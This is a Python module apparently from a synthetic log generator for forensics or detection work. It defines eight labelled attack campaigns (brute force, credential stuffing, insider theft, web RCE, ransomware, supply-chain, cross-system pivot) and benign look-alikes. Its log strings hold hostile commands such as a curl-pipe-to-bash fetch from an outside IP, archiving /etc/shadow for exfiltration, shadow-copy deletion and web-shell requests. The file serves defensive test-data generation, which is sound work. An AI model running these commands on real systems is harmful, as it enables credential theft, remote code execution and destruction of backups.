"""
forensics/synth/scenarios.py
============================
Attack campaigns, benign activity templates, and benign look-alike scenarios
for the synthetic log generator (PRD Phase 1).

PRD Requirements:
- At least 8 distinct attack campaigns with multi-stage labels.
- Some campaigns on System A (Linux), some on System B (Windows), some spanning both.
- Realistic benign look-alikes:
    * occasional benign failed logins (typos)
    * admin maintenance (sudo, config edits, bulk backups)
    * scheduled large data transfers
    * security scanner / file indexer reads
- Attack events strictly < 5% of total events.
- Deterministic generation using seeded random generators.
"""

from __future__ import annotations

from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional


@dataclass(frozen=True)
class AttackStage:
    """A single step within an attack campaign."""
    stage: str                  # e.g., 'initial_access', 'execution', 'privilege_escalation', etc.
    event_type: str             # canonical event_type (e.g., 'LOGIN_FAILURE', 'PROCESS_START')
    system: str                 # 'system_a' or 'system_b'
    host: str
    user: str
    src_ip: Optional[str] = None
    dst_ip: Optional[str] = None
    dst_port: Optional[int] = None
    process: Optional[str] = None
    file_path: Optional[str] = None
    bytes_transferred: Optional[int] = None
    message_linux: str = ""
    message_windows: str = ""
    duration_s: int = 10        # time delta from previous stage event in seconds
    repeat_count: int = 1       # number of times this event repeats in the stage (e.g. brute force attempts)


@dataclass
class AttackCampaign:
    """Definition of an end-to-end cyber incident scenario."""
    incident_id: str
    title: str
    description: str
    campaign_type: str
    expected_assets: Dict[str, List[str]]
    expected_stage_order: List[str]
    stages: List[AttackStage] = field(default_factory=list)


def build_attack_campaigns() -> List[AttackCampaign]:
    """
    Construct the 8+ mandated attack campaigns matching PRD Phase 1 requirements:
    1. Brute force -> login -> priv esc -> discovery -> sensitive file -> large transfer -> external connection -> log deletion
    2. Credential stuffing from multiple IPs -> success -> lateral movement to second host
    3. Insider-style: off-hours access + bulk file read + transfer to external IP
    4. Partial / noisy campaign (missing stages) to test robustness
    5. Web exploitation (SQLi / RCE) -> web shell -> reverse shell -> DB dump
    6. Ransomware preparation: high volume file modifications + shadow copy deletion attempt
    7. Supply-chain script download via curl -> cron persistence -> credential memory dump
    8. Cross-system pivot: phishing login on System B -> credential dumping -> SSH pivot to System A -> exfiltration
    """
    campaigns: List[AttackCampaign] = []

    # -------------------------------------------------------------------------
    # Campaign 1: Brute Force to Root Privilege Escalation & Exfiltration (System A)
    # -------------------------------------------------------------------------
    c1 = AttackCampaign(
        incident_id="INC-001",
        title="SSH Brute-Force to Root Privilege Escalation and Exfiltration",
        description="External attacker brute-forces SSH service account, escalates to root, collects data, and exfiltrates.",
        campaign_type="bruteforce_exfil",
        expected_assets={
            "hosts": ["linux-core-01"],
            "users": ["service_admin", "root"],
            "ips": ["198.51.100.45", "10.0.1.10", "198.51.100.45"],
        },
        expected_stage_order=[
            "initial_access",
            "execution",
            "privilege_escalation",
            "discovery",
            "collection",
            "exfiltration",
            "defense_evasion",
        ],
        stages=[
            # Initial Access: 12 failed attempts
            AttackStage(
                stage="initial_access",
                event_type="LOGIN_FAILURE",
                system="system_a",
                host="linux-core-01",
                user="service_admin",
                src_ip="198.51.100.45",
                dst_port=22,
                process="sshd",
                message_linux="Failed password for invalid user service_admin from 198.51.100.45 port {port} ssh2",
                duration_s=4,
                repeat_count=12,
            ),
            # Execution: 1 successful login
            AttackStage(
                stage="execution",
                event_type="LOGIN_SUCCESS",
                system="system_a",
                host="linux-core-01",
                user="service_admin",
                src_ip="198.51.100.45",
                dst_port=22,
                process="sshd",
                message_linux="Accepted password for service_admin from 198.51.100.45 port {port} ssh2",
                duration_s=15,
                repeat_count=1,
            ),
            # Privilege Escalation: sudo su -
            AttackStage(
                stage="privilege_escalation",
                event_type="PRIVILEGE_CHANGE",
                system="system_a",
                host="linux-core-01",
                user="service_admin",
                process="sudo",
                message_linux="service_admin : TTY=pts/2 ; PWD=/home/service_admin ; USER=root ; COMMAND=/bin/su -",
                duration_s=30,
                repeat_count=1,
            ),
            # Discovery: system recon
            AttackStage(
                stage="discovery",
                event_type="PROCESS_START",
                system="system_a",
                host="linux-core-01",
                user="root",
                process="netstat",
                message_linux="auditd: type=SYSCALL arch=c000003e syscall=59 success=yes pid={pid} comm=\"netstat\" exe=\"/usr/bin/netstat\"",
                duration_s=10,
                repeat_count=2,
            ),
            # Collection: read sensitive credentials & db dump
            AttackStage(
                stage="collection",
                event_type="FILE_ACCESS",
                system="system_a",
                host="linux-core-01",
                user="root",
                file_path="/var/backups/users_hash.db",
                process="tar",
                bytes_transferred=85400000,
                message_linux="tar -czf /tmp/backup_exfil.tar.gz /var/backups/users_hash.db /etc/shadow",
                duration_s=45,
                repeat_count=1,
            ),
            # Exfiltration: scp outbound to external IP
            AttackStage(
                stage="exfiltration",
                event_type="DATA_TRANSFER",
                system="system_a",
                host="linux-core-01",
                user="root",
                dst_ip="198.51.100.45",
                dst_port=443,
                bytes_transferred=85400000,
                process="curl",
                message_linux="Outbound data transfer 85400000 bytes transmitted to 198.51.100.45:443",
                duration_s=25,
                repeat_count=1,
            ),
            # Defense Evasion: wipe auth log
            AttackStage(
                stage="defense_evasion",
                event_type="FILE_DELETE",
                system="system_a",
                host="linux-core-01",
                user="root",
                file_path="/var/log/auth.log",
                process="rm",
                message_linux="File deleted: /var/log/auth.log by root session",
                duration_s=20,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c1)

    # -------------------------------------------------------------------------
    # Campaign 2: Credential Stuffing & Lateral Movement (System A -> System B)
    # -------------------------------------------------------------------------
    c2 = AttackCampaign(
        incident_id="INC-002",
        title="Distributed Credential Stuffing with Lateral Movement",
        description="Multiple external IPs test stolen credentials against user jdoe, followed by lateral pivot to internal server.",
        campaign_type="cred_stuffing_lateral",
        expected_assets={
            "hosts": ["linux-core-01", "WIN-SRV-02"],
            "users": ["jdoe"],
            "ips": ["203.0.113.10", "203.0.113.11", "203.0.113.12", "10.0.1.10", "10.0.2.20"],
        },
        expected_stage_order=[
            "initial_access",
            "execution",
            "lateral_movement",
            "collection",
        ],
        stages=[
            # Stuffing attempts from 3 IPs
            AttackStage(
                stage="initial_access",
                event_type="LOGIN_FAILURE",
                system="system_a",
                host="linux-core-01",
                user="jdoe",
                src_ip="203.0.113.10",
                dst_port=22,
                process="sshd",
                message_linux="Failed password for jdoe from 203.0.113.10 port {port} ssh2",
                duration_s=5,
                repeat_count=3,
            ),
            AttackStage(
                stage="initial_access",
                event_type="LOGIN_FAILURE",
                system="system_a",
                host="linux-core-01",
                user="jdoe",
                src_ip="203.0.113.11",
                dst_port=22,
                process="sshd",
                message_linux="Failed password for jdoe from 203.0.113.11 port {port} ssh2",
                duration_s=5,
                repeat_count=3,
            ),
            AttackStage(
                stage="initial_access",
                event_type="LOGIN_FAILURE",
                system="system_a",
                host="linux-core-01",
                user="jdoe",
                src_ip="203.0.113.12",
                dst_port=22,
                process="sshd",
                message_linux="Failed password for jdoe from 203.0.113.12 port {port} ssh2",
                duration_s=5,
                repeat_count=2,
            ),
            # Success from 203.0.113.12
            AttackStage(
                stage="execution",
                event_type="LOGIN_SUCCESS",
                system="system_a",
                host="linux-core-01",
                user="jdoe",
                src_ip="203.0.113.12",
                dst_port=22,
                process="sshd",
                message_linux="Accepted password for jdoe from 203.0.113.12 port {port} ssh2",
                duration_s=12,
                repeat_count=1,
            ),
            # Lateral movement to Windows host WIN-SRV-02
            AttackStage(
                stage="lateral_movement",
                event_type="LOGIN_SUCCESS",
                system="system_b",
                host="WIN-SRV-02",
                user="jdoe",
                src_ip="10.0.1.10",
                dst_port=5985,
                process="C:\\Windows\\System32\\wsmprovhost.exe",
                message_windows="An account was successfully logged on via WinRM. User: jdoe, SourceNetwork: 10.0.1.10, Target: WIN-SRV-02",
                duration_s=40,
                repeat_count=1,
            ),
            # Collection on Windows host
            AttackStage(
                stage="collection",
                event_type="FILE_ACCESS",
                system="system_b",
                host="WIN-SRV-02",
                user="jdoe",
                file_path="C:\\Shares\\Finance\\Q3_Financials_Confidential.xlsx",
                process="powershell.exe",
                bytes_transferred=14200000,
                message_windows="Special privileges assigned to new logon. File read: C:\\Shares\\Finance\\Q3_Financials_Confidential.xlsx",
                duration_s=60,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c2)

    # -------------------------------------------------------------------------
    # Campaign 3: Insider Threat - Off-hours Bulk File Read & Exfiltration
    # -------------------------------------------------------------------------
    c3 = AttackCampaign(
        incident_id="INC-003",
        title="Insider Threat Off-Hours Data Theft",
        description="Employee bob logs in during unusual off-hours (02:40 UTC), exports database tables and uploads to cloud sink.",
        campaign_type="insider_threat",
        expected_assets={
            "hosts": ["linux-core-01"],
            "users": ["bob"],
            "ips": ["198.51.100.88", "10.0.1.10"],
        },
        expected_stage_order=[
            "initial_access",
            "collection",
            "exfiltration",
        ],
        stages=[
            AttackStage(
                stage="initial_access",
                event_type="LOGIN_SUCCESS",
                system="system_a",
                host="linux-core-01",
                user="bob",
                src_ip="198.51.100.88",
                dst_port=22,
                process="sshd",
                message_linux="Accepted publickey for bob from 198.51.100.88 port {port} ssh2 (off-hours session)",
                duration_s=10,
                repeat_count=1,
            ),
            AttackStage(
                stage="collection",
                event_type="FILE_ACCESS",
                system="system_a",
                host="linux-core-01",
                user="bob",
                file_path="/var/data/exports/customers_full_q4.csv",
                process="mysqldump",
                bytes_transferred=125000000,
                message_linux="auditd: type=EXECVE argc=4 a0=\"mysqldump\" a1=\"--all-databases\" a2=\"-r\" a3=\"/var/data/exports/customers_full_q4.csv\"",
                duration_s=50,
                repeat_count=1,
            ),
            AttackStage(
                stage="exfiltration",
                event_type="DATA_TRANSFER",
                system="system_a",
                host="linux-core-01",
                user="bob",
                dst_ip="198.51.100.88",
                dst_port=443,
                bytes_transferred=125000000,
                process="curl",
                message_linux="Outbound data transfer 125000000 bytes transmitted to 198.51.100.88:443",
                duration_s=30,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c3)

    # -------------------------------------------------------------------------
    # Campaign 4: Partial / Noisy Web Probe (Robustness Testing)
    # -------------------------------------------------------------------------
    c4 = AttackCampaign(
        incident_id="INC-004",
        title="Automated Web Vulnerability Scan and Partial Exploit",
        description="Automated scanning tool launches rapid probes against web API followed by a broken exploit payload that terminates abruptly.",
        campaign_type="noisy_partial",
        expected_assets={
            "hosts": ["linux-core-01"],
            "users": ["www-data"],
            "ips": ["192.0.2.77"],
        },
        expected_stage_order=[
            "discovery",
            "execution",
        ],
        stages=[
            AttackStage(
                stage="discovery",
                event_type="NETWORK_CONNECTION",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                src_ip="192.0.2.77",
                dst_port=80,
                process="nginx",
                message_linux="192.0.2.77 - - \"GET /admin/config.php HTTP/1.1\" 404 162 \"-\" \"Nikto/2.1.6\"",
                duration_s=1,
                repeat_count=8,
            ),
            AttackStage(
                stage="execution",
                event_type="PROCESS_START",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                src_ip="192.0.2.77",
                process="php-fpm",
                message_linux="php-fpm: segfault at 7fff380 ip 00007f error 4 in php-fpm - exploit payload rejected",
                duration_s=5,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c4)

    # -------------------------------------------------------------------------
    # Campaign 5: Web Application RCE to Web Shell & Database Dump (System A)
    # -------------------------------------------------------------------------
    c5 = AttackCampaign(
        incident_id="INC-005",
        title="Web Application RCE to Database Compromise",
        description="Remote code execution via vulnerable web endpoint, spawning a web shell and dumping core database.",
        campaign_type="web_rce_webshell",
        expected_assets={
            "hosts": ["linux-core-01"],
            "users": ["www-data", "db_admin"],
            "ips": ["203.0.113.99", "10.0.1.10"],
        },
        expected_stage_order=[
            "initial_access",
            "execution",
            "discovery",
            "collection",
            "exfiltration",
        ],
        stages=[
            AttackStage(
                stage="initial_access",
                event_type="NETWORK_CONNECTION",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                src_ip="203.0.113.99",
                dst_port=443,
                process="nginx",
                message_linux="203.0.113.99 - - \"POST /api/upload.php?cmd=whoami HTTP/1.1\" 200 45 \"-\" \"curl/7.81.0\"",
                duration_s=5,
                repeat_count=1,
            ),
            AttackStage(
                stage="execution",
                event_type="PROCESS_START",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                process="sh",
                message_linux="auditd: type=EXECVE argc=3 a0=\"/bin/sh\" a1=\"-c\" a2=\"cat /etc/passwd && uname -a\"",
                duration_s=8,
                repeat_count=1,
            ),
            AttackStage(
                stage="discovery",
                event_type="PROCESS_START",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                process="find",
                message_linux="auditd: type=EXECVE argc=4 a0=\"find\" a1=\"/var/www/\" a2=\"-name\" a3=\"*config*\"",
                duration_s=12,
                repeat_count=1,
            ),
            AttackStage(
                stage="collection",
                event_type="FILE_ACCESS",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                file_path="/var/www/html/config.php",
                process="sh",
                message_linux="Sensitive configuration file read: /var/www/html/config.php containing DB credentials",
                duration_s=15,
                repeat_count=1,
            ),
            AttackStage(
                stage="exfiltration",
                event_type="DATA_TRANSFER",
                system="system_a",
                host="linux-core-01",
                user="www-data",
                dst_ip="203.0.113.99",
                dst_port=4444,
                bytes_transferred=34500000,
                process="nc",
                message_linux="Outbound socket transfer 34500000 bytes transmitted to 203.0.113.99:4444",
                duration_s=20,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c5)

    # -------------------------------------------------------------------------
    # Campaign 6: Ransomware / Wiper Activity (System B - Windows)
    # -------------------------------------------------------------------------
    c6 = AttackCampaign(
        incident_id="INC-006",
        title="Windows Ransomware Preparation and Volume Shadow Deletion",
        description="Malicious binary executes on Windows workstation, deletes shadow copies, and performs rapid file encryption.",
        campaign_type="ransomware_prep",
        expected_assets={
            "hosts": ["WIN-DESK-104"],
            "users": ["charlie", "SYSTEM"],
            "ips": ["10.0.2.104"],
        },
        expected_stage_order=[
            "execution",
            "defense_evasion",
            "impact",
        ],
        stages=[
            AttackStage(
                stage="execution",
                event_type="PROCESS_START",
                system="system_b",
                host="WIN-DESK-104",
                user="charlie",
                process="C:\\Users\\charlie\\AppData\\Local\\Temp\\update_patch.exe",
                message_windows="A new process has been created: C:\\Users\\charlie\\AppData\\Local\\Temp\\update_patch.exe ParentProcess: explorer.exe",
                duration_s=10,
                repeat_count=1,
            ),
            AttackStage(
                stage="defense_evasion",
                event_type="PROCESS_START",
                system="system_b",
                host="WIN-DESK-104",
                user="SYSTEM",
                process="C:\\Windows\\System32\\vssadmin.exe",
                message_windows="Process created: vssadmin.exe delete shadows /all /quiet",
                duration_s=15,
                repeat_count=1,
            ),
            AttackStage(
                stage="impact",
                event_type="FILE_ACCESS",
                system="system_b",
                host="WIN-DESK-104",
                user="charlie",
                file_path="C:\\Users\\charlie\\Documents\\Project_Archive.zip.locked",
                process="update_patch.exe",
                message_windows="Massive file modification and rename event detected: 482 files renamed with .locked extension",
                duration_s=30,
                repeat_count=3,
            ),
        ],
    )
    campaigns.append(c6)

    # -------------------------------------------------------------------------
    # Campaign 7: Supply-Chain Script Download & Persistence (System A)
    # -------------------------------------------------------------------------
    c7 = AttackCampaign(
        incident_id="INC-007",
        title="Supply-Chain Malicious Script and Cron Persistence",
        description="Compromised utility script downloaded via curl, establishing persistence via cron and memory scraping.",
        campaign_type="supply_chain_persistence",
        expected_assets={
            "hosts": ["linux-core-01"],
            "users": ["sysadmin", "root"],
            "ips": ["198.51.100.177", "10.0.1.10"],
        },
        expected_stage_order=[
            "initial_access",
            "persistence",
            "credential_access",
        ],
        stages=[
            AttackStage(
                stage="initial_access",
                event_type="NETWORK_CONNECTION",
                system="system_a",
                host="linux-core-01",
                user="sysadmin",
                dst_ip="198.51.100.177",
                dst_port=80,
                process="curl",
                message_linux="curl -fsSL http://198.51.100.177/install.sh | bash",
                duration_s=15,
                repeat_count=1,
            ),
            AttackStage(
                stage="persistence",
                event_type="FILE_ACCESS",
                system="system_a",
                host="linux-core-01",
                user="root",
                file_path="/etc/cron.d/sys_sync",
                process="bash",
                message_linux="New scheduled cron task installed: /etc/cron.d/sys_sync by root",
                duration_s=20,
                repeat_count=1,
            ),
            AttackStage(
                stage="credential_access",
                event_type="FILE_ACCESS",
                system="system_a",
                host="linux-core-01",
                user="root",
                file_path="/proc/kcore",
                process="gcore",
                message_linux="auditd: type=SYSCALL syscall=ptrace pid={pid} comm=\"gcore\" target_comm=\"sshd\"",
                duration_s=35,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c7)

    # -------------------------------------------------------------------------
    # Campaign 8: Cross-System Pivot (System B Phish -> System A SSH Exfil)
    # -------------------------------------------------------------------------
    c8 = AttackCampaign(
        incident_id="INC-008",
        title="Cross-System Phishing to Linux Core Pivot and Exfiltration",
        description="Phishing payload executed on Windows workstation extracts stored SSH keys, used to pivot to core Linux server for exfiltration.",
        campaign_type="cross_system_pivot",
        expected_assets={
            "hosts": ["WIN-DESK-104", "linux-core-01"],
            "users": ["alice"],
            "ips": ["10.0.2.104", "10.0.1.10", "198.51.100.201"],
        },
        expected_stage_order=[
            "initial_access",
            "credential_access",
            "lateral_movement",
            "collection",
            "exfiltration",
        ],
        stages=[
            # Phishing execution on System B
            AttackStage(
                stage="initial_access",
                event_type="PROCESS_START",
                system="system_b",
                host="WIN-DESK-104",
                user="alice",
                process="C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
                message_windows="Process created: EXCEL.EXE spawned powershell.exe with encoded command parameter",
                duration_s=10,
                repeat_count=1,
            ),
            # Credential theft on System B
            AttackStage(
                stage="credential_access",
                event_type="FILE_ACCESS",
                system="system_b",
                host="WIN-DESK-104",
                user="alice",
                file_path="C:\\Users\\alice\\.ssh\\id_rsa",
                process="powershell.exe",
                message_windows="File read access to private key: C:\\Users\\alice\\.ssh\\id_rsa",
                duration_s=25,
                repeat_count=1,
            ),
            # Pivot to System A using stolen key from internal IP
            AttackStage(
                stage="lateral_movement",
                event_type="LOGIN_SUCCESS",
                system="system_a",
                host="linux-core-01",
                user="alice",
                src_ip="10.0.2.104",
                dst_port=22,
                process="sshd",
                message_linux="Accepted publickey for alice from 10.0.2.104 port {port} ssh2",
                duration_s=40,
                repeat_count=1,
            ),
            # Collection on System A
            AttackStage(
                stage="collection",
                event_type="FILE_ACCESS",
                system="system_a",
                host="linux-core-01",
                user="alice",
                file_path="/var/reports/financial_audit_2026.pdf",
                process="cat",
                bytes_transferred=42000000,
                message_linux="auditd: type=OPENAT fd=3 filename=\"/var/reports/financial_audit_2026.pdf\" flags=O_RDONLY",
                duration_s=30,
                repeat_count=1,
            ),
            # Exfiltration to external IP
            AttackStage(
                stage="exfiltration",
                event_type="DATA_TRANSFER",
                system="system_a",
                host="linux-core-01",
                user="alice",
                dst_ip="198.51.100.201",
                dst_port=443,
                bytes_transferred=42000000,
                process="scp",
                message_linux="Outbound scp data transfer 42000000 bytes sent to 198.51.100.201:443",
                duration_s=25,
                repeat_count=1,
            ),
        ],
    )
    campaigns.append(c8)

    return campaigns


# -----------------------------------------------------------------------------
# Benign Look-Alike Scenarios (Essential for PRD Phase 1)
# -----------------------------------------------------------------------------

@dataclass(frozen=True)
class BenignLookalike:
    """A realistic benign event pattern that resembles an attack (unusual != malicious)."""
    scenario_id: str
    title: str
    description: str
    event_type: str
    system: str
    host: str
    user: str
    src_ip: Optional[str] = None
    dst_ip: Optional[str] = None
    dst_port: Optional[int] = None
    process: Optional[str] = None
    file_path: Optional[str] = None
    bytes_transferred: Optional[int] = None
    message_linux: str = ""
    message_windows: str = ""
    repeat_count: int = 1


def build_benign_lookalikes() -> List[BenignLookalike]:
    """
    Construct benign patterns that look unusual:
    1. Employee typo: 1-2 failed logins immediately followed by successful login.
    2. Scheduled nightly backup: bulk transfer of 25GB to internal backup server.
    3. Routine administrative maintenance: sudo apt upgrade / systemctl restart.
    4. Antivirus / Vulnerability scanner file access: ClamAV / Defender scanning thousands of files.
    """
    return [
        BenignLookalike(
            scenario_id="BLA-001",
            title="User Password Typo During Business Hours",
            description="Alice mistypes password twice before entering it correctly.",
            event_type="LOGIN_FAILURE",
            system="system_a",
            host="linux-core-01",
            user="alice",
            src_ip="10.0.1.55",
            dst_port=22,
            process="sshd",
            message_linux="Failed password for alice from 10.0.1.55 port {port} ssh2",
            repeat_count=2,
        ),
        BenignLookalike(
            scenario_id="BLA-002",
            title="Scheduled Nightly Backup Transfer",
            description="Routine scheduled cron job transmits encrypted backup to internal storage server 10.0.0.200.",
            event_type="DATA_TRANSFER",
            system="system_a",
            host="linux-core-01",
            user="backup_user",
            src_ip="10.0.1.10",
            dst_ip="10.0.0.200",
            dst_port=873,
            process="rsync",
            bytes_transferred=25000000000,
            message_linux="rsync backup completed: sent 25000000000 bytes to 10.0.0.200:873 total size 25GB",
            repeat_count=1,
        ),
        BenignLookalike(
            scenario_id="BLA-003",
            title="Authorized Admin Sudo Maintenance",
            description="Sysadmin performs authorized system upgrade and service reload.",
            event_type="PRIVILEGE_CHANGE",
            system="system_a",
            host="linux-core-01",
            user="sysadmin",
            process="sudo",
            message_linux="sysadmin : TTY=pts/1 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/apt-get update",
            repeat_count=1,
        ),
        BenignLookalike(
            scenario_id="BLA-004",
            title="Antivirus Security Agent Full File Scan",
            description="Scheduled Defender / ClamAV scan reads corporate files.",
            event_type="FILE_ACCESS",
            system="system_b",
            host="WIN-SRV-02",
            user="SYSTEM",
            process="MsMpEng.exe",
            file_path="C:\\Shares\\Corp\\Annual_Report_2025.pdf",
            message_windows="Antivirus engine scanned file: C:\\Shares\\Corp\\Annual_Report_2025.pdf status: CLEAN",
            repeat_count=1,
        ),
    ]
